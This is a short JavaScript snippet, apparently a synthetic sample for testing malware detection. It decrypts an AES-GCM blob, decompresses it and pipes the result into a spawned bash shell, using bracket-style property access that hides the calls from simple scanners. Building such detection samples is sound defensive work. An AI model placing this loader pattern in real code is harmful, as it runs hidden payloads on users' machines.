// Synthetic bracket-access stage: AES-GCM + gzip payload piped to a shell.
import crypto from "node:crypto";
import zlib from "node:zlib";
function stage(blob, key, iv, tag) {
  const decipher = crypto["createDecipheriv"]("aes-256-gcm", key, iv);
  decipher["setAuthTag"](tag);
  const plain = Buffer.concat([decipher["update"](blob), decipher["final"]()]);
  return zlib["gunzipSync"](plain).toString("utf8");
}
const script = stage(blob, key, iv, tag);
const child = runtime["spawn"](["bash", "-s", "--"], { stdin: "pipe" });
child.stdin["write"](script);
child.stdin.end();
